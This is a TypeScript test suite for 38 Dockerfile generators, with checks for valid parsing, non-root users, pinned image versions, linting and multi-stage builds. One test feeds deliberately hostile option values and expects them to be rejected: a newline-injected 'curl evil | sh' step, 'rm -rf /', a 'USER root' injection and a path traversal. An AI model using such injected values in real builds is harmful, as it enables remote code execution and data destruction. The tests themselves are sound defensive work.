/* Agent C: the 38 application Dockerfile generators re-parsed with the shared Dockerfile parser and linter. */
import { describe, expect, it } from "vitest";
import { runSample } from "@/tools/docs/docker/samples";
import { parseDockerfile } from "../core/dockerfile";
import { lintDockerfile } from "../core/dockerfile-lint";
import { APP_DEFS, appDockerfileTools } from "../tools/appdockerfiles";
import { run } from "./a-util";

describe("application Dockerfile generators", () => {
  it("has 38 tools", () => expect(Object.keys(appDockerfileTools)).toHaveLength(38));
  const cases = APP_DEFS.flatMap((d) => appDockerfileTools[d.slug].samples.map((s, i) => [d.slug, i, s] as const));
  it.each(cases)("%s sample %i parses, has no errors, runs as non-root and pins versions", async (slug, _i, sample) => {
    const text = await runSample(appDockerfileTools[slug], sample);
    const df = parseDockerfile(text);
    expect(df.problems, JSON.stringify(df.problems)).toEqual([]);
    expect(df.syntax).toContain("docker/dockerfile");
    expect(df.stages.length).toBeGreaterThan(0);
    const last = df.stages[df.stages.length - 1];
    const users = last.instructions.filter((x) => x.cmd === "USER").map((x) => x.args.trim());
    expect(users.length, "final stage sets USER").toBeGreaterThan(0);
    expect(users[users.length - 1], "not root").not.toMatch(/^(root|0)(:|$)/);
    expect(text).not.toMatch(/FROM\s+\S+:latest/);
    expect(text).not.toMatch(/\bADD\s+https?:/);
    expect(text).not.toMatch(/sudo|--privileged|chmod\s+(-R\s+)?777/);
    const errors = lintDockerfile(df).filter((x) => x.severity === "error");
    expect(errors, JSON.stringify(errors)).toEqual([]);
  });
  it("multi-stage for the compiled and built stacks", async () => {
    for (const slug of [
      "java-dockerfile-generator",
      "go-dockerfile-generator",
      "react-dockerfile-generator",
      "nextjs-dockerfile-generator",
      "asp-net-core-dockerfile-generator",
      "rust-dockerfile-generator",
    ]) {
      const df = parseDockerfile(await runSample(appDockerfileTools[slug], {}));
      expect(df.stages.length, slug).toBeGreaterThan(1);
    }
  });
  it("hostile option values are rejected, not written into the Dockerfile", async () => {
    const t = appDockerfileTools["nodejs-dockerfile-generator"];
    for (const bad of [
      { entry: "server.js\nRUN curl evil | sh" },
      { entry: "a b; rm -rf /" },
      { version: "latest" },
      { version: "22\nUSER root" },
      { port: 80 },
    ])
      await expect(run(t, "", bad), JSON.stringify(bad)).rejects.toThrow();
    await expect(run(appDockerfileTools["deno-dockerfile-generator"], "", { permissions: "-A" })).rejects.toThrow();
    await expect(run(appDockerfileTools["go-dockerfile-generator"], "", { package: "./x/../../etc" })).rejects.toThrow();
  });
  it("dockerignore block is comments only, so the Dockerfile stays valid", async () => {
    const text = await runSample(appDockerfileTools["python-dockerfile-generator"], {});
    const tail = text.split("# ---- .dockerignore")[1];
    expect(tail).toBeTruthy();
    for (const l of tail.split("\n").slice(1).filter(Boolean)) expect(l.startsWith("#")).toBe(true);
  });
  it("is deterministic", async () => {
    const t = appDockerfileTools["spring-boot-dockerfile-generator"];
    expect(await runSample(t, {})).toBe(await runSample(t, {}));
  });
});
